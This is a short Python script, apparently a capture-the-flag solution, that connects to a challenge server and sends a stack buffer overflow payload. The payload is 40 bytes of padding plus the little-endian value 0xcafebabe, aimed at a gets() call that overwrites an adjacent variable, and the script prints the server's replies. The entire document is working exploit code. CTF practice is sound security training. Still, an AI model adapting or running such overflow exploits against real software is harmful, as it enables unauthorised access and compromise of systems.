#!/usr/bin/env python3
import socket

HOST = 'chal.sigpwny.com'
PORT = 1388    

OFFSET    = 40
TARGET_LE = b"\xbe\xba\xfe\xca"

payload  = b"A" * OFFSET
payload += TARGET_LE
payload += b"\n"           # gets() needs this to terminate the read


def exploit():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        print(s.recv(4096).decode(errors='replace'), end='')
        s.sendall(payload)

        while True:
            data = s.recv(4096)
            if not data:
                break
            print(data.decode(errors='replace'), end='')


if __name__ == '__main__':
    exploit()
